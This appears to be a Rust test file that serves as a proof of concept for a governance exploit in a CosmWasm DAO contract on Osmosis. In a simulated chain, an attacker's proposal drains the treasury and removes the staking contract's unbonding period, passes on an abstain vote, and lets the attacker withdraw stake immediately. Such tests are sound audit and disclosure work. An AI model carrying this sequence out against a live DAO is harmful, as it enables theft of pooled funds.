use cosmwasm_std::{coins, Addr, BankMsg, CosmosMsg, Decimal, Uint128, WasmMsg};
use cw3::Status;
use cw3::Vote;
use cw_multi_test::Executor;
use cw_utils::Duration;
use osmo_bindings::OsmosisMsg;

use crate::msg::GovToken;
use crate::tests::suite::SuiteBuilder;
use crate::threshold::Threshold;

const EXISTING_STAKE: u128 = 1_722_266_657;
const ATTACKER_STAKE: u128 = 738_300_000;
const ATTACKER_DEPOSIT: u128 = 500_000;
const TREASURY_UION: u128 = 1_931_931_671;
const DENOM: &str = "uion";

fn setup() -> crate::tests::suite::Suite {
    let mut suite = SuiteBuilder::new()
        .with_gov_token(GovToken::Create {
            denom: DENOM.to_string(),
            label: "ION staking".to_string(),
            stake_contract_code_id: 0,
            unstaking_duration: Some(Duration::Height(10)),
        })
        .with_threshold(Threshold {
            threshold: Decimal::percent(50),
            quorum: Decimal::percent(30),
            veto_threshold: Decimal::percent(30),
        })
        .with_periods(Some(Duration::Height(10)), Some(Duration::Height(10)))
        .with_deposits(Some(Uint128::new(50_000)), Some(Uint128::new(ATTACKER_DEPOSIT)))
        .with_funds(vec![
            ("treasury", TREASURY_UION),
            ("attacker", ATTACKER_DEPOSIT),
        ])
        .with_staked(vec![
            ("existing-staker", EXISTING_STAKE),
            ("attacker", ATTACKER_STAKE),
        ])
        .build();
    let dao = suite.dao.clone();
    suite
        .app()
        .send_tokens(
            Addr::unchecked("treasury"),
            dao.clone(),
            coins(TREASURY_UION, DENOM).as_slice(),
        )
        .unwrap();
    suite
}

#[test]
fn proposal_can_set_staking_duration_none_and_bypass_14d_unstake_lock() {
    let mut suite = setup();
    let stake = suite.stake.clone();
    let drain = CosmosMsg::<OsmosisMsg>::from(BankMsg::Send {
        to_address: "attacker".to_string(),
        amount: coins(TREASURY_UION, DENOM),
    });
    let update_cfg = CosmosMsg::<OsmosisMsg>::from(WasmMsg::Execute {
        contract_addr: stake.to_string(),
        msg: cosmwasm_std::to_binary(&ion_stake::msg::ExecuteMsg::UpdateConfig {
            admin: None,
            duration: None,
        })
        .unwrap(),
        funds: vec![],
    });
    suite
        .propose("attacker", "harmless", "", "drain + remove unbonding", vec![drain, update_cfg], Some(ATTACKER_DEPOSIT))
        .unwrap();
    suite.vote("attacker", 1, Vote::Abstain).unwrap();
    suite.app().advance_blocks(10);
    assert_eq!(suite.query_proposal(1).unwrap().status, Status::Passed);
    suite.execute_proposal("anyone", 1).unwrap();
    suite.claim_deposit("attacker", 1).unwrap();

    // Verify stake contract config now has unstaking_duration None
    let cfg: ion_stake::msg::GetConfigResponse = suite
        .app()
        .wrap()
        .query_wasm_smart(&stake, &ion_stake::msg::QueryMsg::GetConfig {})
        .unwrap();
    assert!(cfg.unstaking_duration.is_none(), "proposal must set duration None");

    let before = suite
        .app()
        .wrap()
        .query_balance("attacker", DENOM)
        .unwrap()
        .amount;
    suite.unstake("attacker", ATTACKER_STAKE).unwrap();
    let after = suite
        .app()
        .wrap()
        .query_balance("attacker", DENOM)
        .unwrap()
        .amount;
    assert_eq!(after.u128() - before.u128(), ATTACKER_STAKE, "principal returned immediately, no 14d lock");
    assert_eq!(after.u128(), TREASURY_UION + ATTACKER_DEPOSIT + ATTACKER_STAKE);
    println!("UNLOCK_BYPASS_OK: proposal included stake UpdateConfig(duration=null); attacker received treasury + deposit + principal immediately at execute; unstaking_duration=None");
}
